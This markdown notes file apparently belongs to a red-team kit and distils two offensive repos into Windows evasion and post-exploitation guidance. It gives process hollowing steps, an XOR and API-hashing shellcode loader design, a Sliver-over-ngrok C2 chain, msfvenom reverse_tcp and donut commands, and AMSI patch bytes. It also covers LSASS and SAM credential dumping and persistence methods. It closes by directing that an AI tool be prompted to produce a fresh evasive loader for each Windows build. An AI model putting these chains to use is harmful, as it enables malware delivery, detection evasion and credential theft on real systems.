# 05 — Windows evasion & post-exploitation (GhostStrike + Powershell-Attack-Guide)

> For labs / authorized systems only. This is the distillation of techniques from 2 repos: `stivenhacker/GhostStrike` (C++ process hollowing + shellcode encryption) and `rootclay/Powershell-Attack-Guide` (PowerShell v2 post-ex).

## 1. GhostStrike — evasion architecture

Read from `GhostStrike.cpp` (12.4 KB):

| Technique | How the code does it | What it defeats / what catches it |
|---|---|---|
| **Custom API hashing** | `hash_function()`: per character `hash = ror(hash, 13); hash += c;` (DWORD); walk PEB → `Ldr` → module export table, compare function-name hashes | Avoids an import table with suspicious API names (static signature); userland EDR hooks still see the call if hooked at `ntdll` |
| **Dynamic API resolution** | `get_api_function(module_hash, func_hash)` returns `FARPROC` | No literal `GetProcAddress` needed; detected via behavior (API call sequence) or ETW |
| **Base64 shellcode** | `base64_encode/decode` (standard 64 table) | Hides static shellcode in the file/embedded in a .h header |
| **CryptoAPI key** | `CryptAcquireContextA` + `CryptGenRandom` (advapi32) generate a random key | Key is not hardcoded → no fixed signature |
| **XOR encryption** | XOR shellcode with the key before writing into the target process | Static scans miss raw shellcode; runtime memory scans still catch it without added sleep/EDR bypass |
| **Control flow flattening** | Flatten the CFG | Hinders reading/IDA; defeats weak decompiler heuristics |

**Operational chain (per the README):**

```
ngrok tcp 443
Sliver C2: generate --mtls x.tcp.ngrok.io → YourFile.exe
listener: mtls --lhost 0.0.0.0 --lport 443
donut -i YourFile.exe -a 2 -f 1 -o YourFile.bin      # exe → shellcode
xxd -i YourFile.bin > YourFile.h
nhúng YourFile.h vào GhostStrike.cpp → compile → run
```

**Process hollowing (inside GhostStrike):**

1. `CreateProcess` victim (suspended) → obtain PID/thread handle.
2. `NtUnmapViewOfSection` unmaps the target process's original image.
3. `VirtualAllocEx` allocates RWX / PAGE_EXECUTE_READWRITE memory.
4. `WriteProcessMemory` writes the (XOR-decrypted) shellcode + fake PE header.
5. `SetThreadContext` points `RIP`/`AddressOfEntryPoint` at the shellcode.
6. `ResumeThread` runs it.

**Counters / detection:** EDR kernel callbacks (`PsSetCreateProcessNotifyRoutineEx`, ETW Ti), memory scan (sleep obfuscation/encrypt while idle), `VirtualAllocEx` RWX alert → use `NtAllocateVirtualMemory` + section mapping, module stomping, or flip `PROTECT` to RX before running. Standard upgrades to use: indirect syscalls, unhooking `ntdll.dll`, extended API hashing.

## 2. Powershell-Attack-Guide — 13 chapters

| Chapter | Content | Use |
|---|---|---|
| 1–2 | Basic syntax, writing & invoking scripts (`-ExecutionPolicy Bypass`, `-EncodedCommand`, `IEX`) | run payloads without touching disk |
| 3 | Socket programming (`System.Net.Sockets.TcpClient`) | pure-PS reverse shell |
| 4 | Port scan + service brute (`System.Net.Sockets`, `Test-NetConnection`) | internal enumeration |
| 5 | Multithreading (`RunspacePool`, `Jobs`) | faster scanning |
| 6 | WMI / .NET objects (`Get-WmiObject`, `[System.Management]`) | recon, persistence, creds |
| 7 | Win32 API from PS (`Add-Type` P/Invoke, `VirtualAlloc`, `CreateThread`) | in-process shellcode, unhook |
| 8 | Injection: reflective load (`[Reflection.Assembly]::Load`), process injection via PS | post-ex |
| 9 | Obfuscation: `Invoke-Obfuscation`, base64, tick marks, `-'`, concat, `iex` | evade signatures |
| 10 | Log operations: transcript, `Start-Transcript`, clear history, ETW/AMSI considerations | reduce traces |
| 11–12 | Real-world scenarios, pentest toolset | recon, lateral |
| 13 | Frameworks: Empire, Cobalt Strike, PowerSploit, Nishang | C2 |

**PS v2 note:** Win7 and later still ship PS v2 (old engine, weaker logging/AMSI) → `powershell.exe -Version 2 -ExecutionPolicy Bypass -File x.ps1`.

**AMSI/ETW bypass (field additions):** patch `amsi.dll!AmsiScanBuffer` (x64: `mov eax, 0x80070057; ret`), disable ETW providers via `EtwEventWrite`, or run inside PS v2. Caught by ETW Ti / Defender behavior.

## 3. Compact Windows post-exploit workflow

```
whoami /all
systeminfo | findstr /B /C:"OS Name" /C:"OS Version"
net user & net localgroup administrators
wmic /namespace:\\root\SecurityCenter2 path AntiVirusProduct get displayName   (AV)
tasklist /svc & netstat -ano
```

- **Privilege escalation:** unquoted service path, weak service permissions (`accesschk`), AlwaysInstallElevated, token privileges (`SeImpersonate` → PrintSpoofer/GodPotato), scheduled tasks, DLL hijack.
- **Credential access:** LSASS dump (comsvcs.dll MiniDump / procdump), SAM (`reg save`), DPAPI, browser stores, `cmdkey /list`.
- **Lateral:** WinRM (`Enter-PSSession`), SMB, PsExec (impacket), WMI, remote scheduled task.
- **Persistence:** Registry Run, Scheduled Task, Service, WMI event subscription, startup folder.

## 4. Into the kit

- `knowledge/payloads.json` has a `powershell` group (one-liner reverse shell, AMSI bypass, encoded command).
- When a payload is needed: generate with `msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=... LPORT=... -f csharp` → encode/XOR → C# loader as in the eval corpus (`shellcode-loader`).
- Every GhostStrike technique is a *pattern*: API hashing, dynamic resolve, XOR/CryptoAPI, hollowing — use them to prompt GAUGE to cut a new loader for each Windows build and explicitly state "what catches it".
